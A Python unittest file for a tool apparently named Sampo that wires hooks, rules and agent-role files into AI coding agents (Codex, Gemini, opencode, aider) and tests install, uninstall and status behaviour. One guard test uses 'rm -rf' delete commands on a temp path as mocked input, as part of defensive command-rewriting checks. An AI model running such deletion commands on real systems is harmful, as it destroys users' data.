        raw = b'[model]\nname = "\xff\xfe"\n'
        with open(path, "wb") as f:
            f.write(raw)
        p = self.fm("agents", "install", "codex", env=self.env, check=False, timeout=20)
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("config.toml is not UTF-8 text", p.stdout + p.stderr)
        with open(path, "rb") as f:
            self.assertEqual(f.read(), raw, "refused before any write: the file is untouched")

    def test_codex_permission_request_keeps_its_tool_and_subagent_start_gets_the_digest(self):  # T-14071
        from sampo import agents
        self.assertEqual(agents.EVENTS["codex"]["PermissionRequest"], "PermissionRequest")
        self.assertEqual(agents.EVENTS["codex"]["SubagentStart"], "SubagentStartContext")
        seen = []
        with mock.patch.object(agents, "_run", side_effect=lambda ev, payload: seen.append((ev, payload)) or (0, "", "")):
            agents._hook("codex", "PermissionRequest", json.dumps({"session_id": "c1", "tool_name": "Bash",
                                                                   "tool_input": {"command": "ls"}}))
            agents._hook("codex", "SubagentStart", json.dumps({"session_id": "c1", "agent_type": "Explore"}))
        self.assertEqual(seen[0][0], "PermissionRequest")
        self.assertEqual((seen[0][1]["tool_name"], seen[0][1]["tool_input"]), ("Bash", {"command": "ls"}))
        self.assertEqual(seen[1][0], "SubagentStartContext")

    def test_a_system_message_rides_in_the_same_object_on_codex_and_gemini(self):  # T-11468
        import contextlib
        import io
        from sampo import agents
        cases = [("codex", "SessionStart", {"systemMessage": "M", "hookSpecificOutput": {"additionalContext": "C"}},
                  {"systemMessage": "M", "hookSpecificOutput": {"hookEventName": "SessionStart", "additionalContext": "C"}}),
                 ("codex", "Stop", {"systemMessage": "M", "decision": "block", "reason": "keep going"},
                  {"decision": "block", "reason": "keep going", "systemMessage": "M"}),
                 ("gemini", "SessionStart", {"systemMessage": "M"}, {"systemMessage": "M"}),
                 ("codex", "PreToolUse", {"hookSpecificOutput": {"additionalContext": "C"}},
                  {"hookSpecificOutput": {"hookEventName": "PreToolUse", "additionalContext": "C"}})]
        for agent, event, hook_out, want in cases:
            buf = io.StringIO()
            with mock.patch.object(agents, "_run", return_value=(0, json.dumps(hook_out), "")), \
                    contextlib.redirect_stdout(buf):
                agents._hook(agent, event, json.dumps({"session_id": "s1"}))
            lines = buf.getvalue().strip().splitlines()
            self.assertEqual(1, len(lines), (agent, event, lines))
            self.assertEqual(want, json.loads(lines[0]), (agent, event))

    def test_the_command_the_guard_repaired_is_the_one_each_host_runs(self):  # T-11468
        import contextlib
        import io
        from sampo import agents
        fixed = {"hookSpecificOutput": {"hookEventName": "PreToolUse", "permissionDecision": "allow", "additionalContext": "N",
                                        "updatedInput": {"command": "rm -rf /tmp/a", "timeout": 5}}}

        def answer(agent, event, command):
            key = ("tool", "args") if agent == "opencode" else ("tool_name", "tool_input")
            buf = io.StringIO()
            with mock.patch.object(agents, "_run", return_value=(0, json.dumps(fixed), "")), contextlib.redirect_stdout(buf):
                self.assertEqual(agents._hook(agent, event, json.dumps({"session_id": "s1", "applies_args": True, key[0]: "bash",
                                                                        key[1]: {"command": command}})), 0)
            return json.loads(buf.getvalue() or "{}")
        asked = "X=/tmp/a; rm -rf $X"
        self.assertEqual(answer("codex", "PreToolUse", asked)["hookSpecificOutput"],
                         {"hookEventName": "PreToolUse", "permissionDecision": "allow", "updatedInput": {"command": "rm -rf /tmp/a"},
                          "additionalContext": "N"})
        self.assertEqual(answer("gemini", "BeforeTool", asked),
                         {"hookSpecificOutput": {"hookEventName": "BeforeTool", "tool_input": {"command": "rm -rf /tmp/a"}},
                          "systemMessage": "N"})
        self.assertEqual(answer("opencode", "PreToolUse", asked), {"args": {"command": "rm -rf /tmp/a"}, "context": "N"})
        # GR-1: a call with no command string to put it in is refused, with the command that may run: it ran as asked before
        for agent, event, ti in (("codex", "PreToolUse", {"command": ["bash", "-lc", asked]}), ("codex", "PreToolUse", {"cmd": asked}),
                                 ("gemini", "BeforeTool", {"command": ["bash", "-lc", asked]}), ("opencode", "PreToolUse", {"cmd": asked}),
                                 ("opencode", "PreToolUse", {"command": asked})):  # the last: a plugin copy that applies no args
            key = ("tool", "args") if agent == "opencode" else ("tool_name", "tool_input")
            out, err = io.StringIO(), io.StringIO()
            with self.subTest(agent=agent, ti=ti), mock.patch.object(agents, "_run", return_value=(0, json.dumps(fixed), "")), \
                    contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                code = agents._hook(agent, event, json.dumps({"session_id": "s1", key[0]: "bash", key[1]: ti}))
                said = out.getvalue() + err.getvalue()
                self.assertTrue(code == 2 or '"deny"' in said, (code, said))
                self.assertIn("rm -rf /tmp/a", said)

    def test_install_writes_each_subagent_role_as_the_hosts_own_agent_file(self):
        import tomllib
        from sampo import core as c
        roles = sorted(c.HOST_ROLE + name for name in c.AGENT_KINDS)
        rels = {"codex": ".codex/agents/{}.toml", "gemini": ".gemini/agents/{}.md", "opencode": ".config/opencode/agents/{}.md"}
        for host, rel in rels.items():
            self.fm("agents", "install", host, env=self.env)
            for r in roles:
                path = os.path.join(self.h, rel.format(r))
                self.assertTrue(os.path.isfile(path), f"{host}: {r}")
                text = read_text(path)
                self.assertIn(f"fm agents install {host}", text, r)  # the marker: uninstall knows the file is Sampo's
                if host == "codex":
                    self.assertEqual(tomllib.loads(text)["name"], r)
            self.fm("agents", "uninstall", host, env=self.env)
            for r in roles:
                self.assertFalse(os.path.exists(os.path.join(self.h, rel.format(r))), f"{host}: {r}")


class Block(ForemanTestCase):
    def test_removing_the_block_never_joins_the_users_lines(self):
        from sampo import agents as a
        put = a._block("a\n", "S", "E", "x")
        self.assertEqual(a._block(put, "S", "E", None), "a\n")
        self.assertEqual(a._block(put + "b\n", "S", "E", None), "a\n\nb\n")
        self.assertEqual(a._block(a._block(put + "b\n", "S", "E", "y"), "S", "E", None), "a\n\nb\n")

    def test_a_block_an_older_install_marked_foreman_is_replaced_and_found(self):  # T-2946
        from sampo import agents as a
        old = a.MD_START.replace("sampo", "foreman") + "\nold\n" + a.MD_END.replace("sampo", "foreman") + "\n"
        new = old.replace("foreman", "sampo")
        self.assertEqual(a._block("a\n" + old, a.MD_START, a.MD_END, None), a._block("a\n" + new, a.MD_START, a.MD_END, None))
        self.assertEqual(a._block("a\n" + old, a.MD_START, a.MD_END, "new").count("old"), 0)
        self.assertEqual(a._block("a\n" + old, a.MD_START, a.MD_END, "new").count(a.MD_START), 1)


class Judgment(ForemanTestCase):
    def test_judgment_the_plan_line_names_the_plan_shape_and_calibration_with_no_growth(self):  # T-2344
        from sampo import agents as a
        text = a.rules_text()
        line = next(x for x in text.splitlines() if "fm task new" in x)
        for word in ("readings", "fails-if", "Choice N (NN%)", "fm outcomes --judgment", "--focus", "refused"):
            self.assertIn(word, line)
        self.assertLessEqual(len(line), 192)  # the plan line before T-2344: rewritten in place, not added to
        self.assertEqual(len(text.splitlines()), 7)  # and no new line (the block's paths vary by install, so not chars)
        self.assertIn("`fm which X`", text)  # T-2378: #5's line, for a host with no after-tool event to route
        self.assertIn("fm ask ID plugin --later", text)


class SelfRunningAgentsLine(ForemanTestCase):  # T-2364
    def test_the_agents_block_names_the_tick_and_the_trigger_table(self):
        from sampo import agents as a
        text = a.rules_text()
        self.assertIn("fm night --tick", text)
        self.assertIn("fm triggers", text)
        self.assertEqual(len(text.splitlines()), 7)


class ProofLine(ForemanTestCase):  # T-2395
    def test_proof_line_tells_other_agents_to_run_fm_proof_before_calling_work_verified(self):
        from sampo import agents as a
        text = a.rules_text()
        self.assertIn("fm prove --rollup", text)
        self.assertEqual(len(text.splitlines()), 7)  # in an existing line, no new one


class ModelLine(ForemanTestCase):  # T-2489: the model layer's rule reaches other agents in an existing line
    def test_the_agents_block_says_a_model_advises_and_a_run_decides(self):
        from sampo import agents as a
        text = a.rules_text()
        line = next(x for x in text.splitlines() if "fresh evidence" in x)
        self.assertIn("a model's answer advises", line)
        self.assertEqual(len(text.splitlines()), 7)


class HookCoverage(unittest.TestCase):
    def render(self, action, agent, *flags):
        from sampo import agents, cli
        args = cli._build_parser(only="agents").parse_args(["agents", action, agent, *flags])
        with mock.patch.object(agents, "apply", return_value=([], ["existing note"])), \
                mock.patch.object(agents, "status", return_value={"agent": agent}), \
                contextlib.redirect_stdout(io.StringIO()) as stdout:
            args.fn(args)
        return stdout.getvalue()

    def test_install_names_the_missing_stop_and_skipped_checks_even_if_unchanged(self):
        text = self.render("install", "opencode")
        notes = json.loads(self.render("install", "opencode", "--json"))["notes"]
        self.assertIn("existing note", notes)
        gaps = [n for n in notes if "Stop" in n]
        self.assertEqual(len(gaps), 1)
        self.assertIn(gaps[0], text)
        for word in ("opencode", "drive", "done-gate"):
            self.assertIn(word, gaps[0])

    def test_only_install_reports_the_events_missing_from_the_actual_adapter(self):
        self.assertNotIn("Stop", self.render("install", "codex"))
        self.assertNotIn("Stop", self.render("uninstall", "opencode"))
        self.assertNotIn("Stop", self.render("install", "gemini"))  # T-10610: AfterAgent is its Stop
        self.assertIn("Stop", self.render("install", "opencode"))


class Aider(ForemanTestCase):  # T-10612: aider has no hook or MCP, so its install is a conventions file and aider's config
    def setUp(self):
        super().setUp()
        self.h = os.path.join(self.tmp, "home")
        os.makedirs(self.h)
        self.env = {"HOME": self.h, "XDG_CONFIG_HOME": "", "CODEX_HOME": ""}
        self.conf = os.path.join(self.h, ".aider.conf.yml")
        self.conv = os.path.join(self.h, ".aider", "CONVENTIONS.md")

    def agents(self, *args, check=True):
        return self.fm("agents", *args, env=self.env, check=check)

    def test_install_writes_a_conventions_file_read_by_aider_and_status_sees_it(self):
        with open(self.conf, "w", encoding="utf-8") as f:
            f.write("model: gpt-4o\n")  # the user's own key must survive install and uninstall
        before = read_text(self.conf)
        self.assertEqual(self.agents("install", "aider").returncode, 0)
        conf = read_text(self.conf)
        self.assertIn("model: gpt-4o", conf)
        self.assertIn(self.conv, conf)  # aider reads the conventions file on start (its read: key)
        self.assertIn("git-commit-verify: true", conf)  # aider commits with --no-verify unless told otherwise
        self.assertIn("auto-lint: true", conf)
        self.assertIn("lint-cmd: \"sh -c ", conf)  # aider appends the edited file: sh drops it, fm check takes none
        self.assertIn("check --affected' sh\"", conf)
        self.assertIn("test-cmd: \"sh -c ", conf)
        text = read_text(self.conv)
        self.assertNotIn("MCP server has the same state", text)  # aider has no MCP server
        self.assertNotIn("A refused command", text)  # nothing refuses a command in aider
        self.assertIn("fm next", text)
        self.assertIn("cannot enforce", text)  # what aider lacks is said in the file, not left implied
        listed = json.loads(self.agents("list", "--json").stdout)["agents"]
        self.assertTrue(next(a for a in listed if a["agent"] == "aider")["installed"])
        self.agents("uninstall", "aider")
        self.assertEqual(read_text(self.conf), before)
        self.assertFalse(os.path.exists(self.conv))

    def test_a_users_own_read_key_is_said_and_status_is_not_installed(self):
        with open(self.conf, "w", encoding="utf-8") as f:
            f.write("read: [docs/own.md]\n")  # aider keeps one read: value, so Sampo's conventions file can't ride along
        before = read_text(self.conf)
        r = self.agents("install", "aider")
        self.assertIn("will not load", r.stdout)  # the install names the path to add, instead of keeping it silently
        self.assertNotIn(self.conv, read_text(self.conf))
        listed = json.loads(self.agents("list", "--json").stdout)["agents"]
        aider = next(a for a in listed if a["agent"] == "aider")
        self.assertFalse(aider["installed"])  # not loaded means not installed, whatever the files say
        self.assertIn("not loaded", aider["detail"])
        self.agents("uninstall", "aider")
        self.assertEqual(read_text(self.conf), before)


class StaleForms(ForemanTestCase):  # T-11152: a wired form whose plugin path is gone is named, a present one is not
    def hooks_file(self, command):
        path = os.path.join(self.tmp, "hooks.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": command}]}]}}, f)
        return {"hooks": path, "mcp": path + ".none", "rules": path + ".none"}

    def test_a_hook_naming_a_gone_plugin_path_is_reported_and_a_present_one_is_not(self):
        from unittest import mock
        from sampo import agents
        gone = os.path.join(self.tmp, "moved-plugin", "hooks", "hook")
        with mock.patch.object(agents, "_files", return_value=self.hooks_file(f"{gone} --agent codex PreToolUse")):
            got = agents.status("codex")
        self.assertTrue(got["installed"])
        self.assertEqual(got["stale"], [gone])
        present = os.path.join(self.tmp, "plugin", "hooks", "hook")
        os.makedirs(os.path.dirname(present))
        open(present, "w", encoding="utf-8").close()
        with mock.patch.object(agents, "_files", return_value=self.hooks_file(f"{present} --agent codex PreToolUse")):
            self.assertEqual(agents.status("codex")["stale"], [])

    def test_the_agents_list_prints_the_warning_with_the_command_that_repairs_it(self):
        import contextlib
        import io
        from unittest import mock
        from sampo import agents, cli
        gone, real = os.path.join(self.tmp, "moved-plugin", "hooks", "hook"), agents._files
        none = {k: os.path.join(self.tmp, "none") for k in ("hooks", "mcp", "rules")}
        wired = self.hooks_file(f"{gone} --agent codex PreToolUse")
        with mock.patch.object(agents, "_files", side_effect=lambda a: {**real(a), **(wired if a == "codex" else none)}), \
                contextlib.redirect_stdout(io.StringIO()) as out:
            cli.main(["agents", "list"])
        self.assertIn(f"warn: {gone} is gone", out.getvalue())
        self.assertIn("reinstall with fm agents install codex", out.getvalue())
        self.assertEqual(out.getvalue().count("warn:"), 1, out.getvalue())


class DeleteTestsMock(unittest.TestCase):  # T-15762: the builder's and the reproducer's texts say a delete test mocks the call
    RULE = "a test about a delete, kill or move mocks the call and names no real path"

    def test_builder_and_reproducer_state_the_rule_in_one_sentence(self):
        agents = os.path.join(os.path.dirname(os.path.dirname(os.path.realpath(__file__))), "agents")
        for name in ("builder.md", "reproducer.md"):
            with self.subTest(agent=name):
                text = " ".join(read_text(os.path.join(agents, name)).split()).lower()  # a wrapped line still reads as one
                self.assertIn(self.RULE, text)
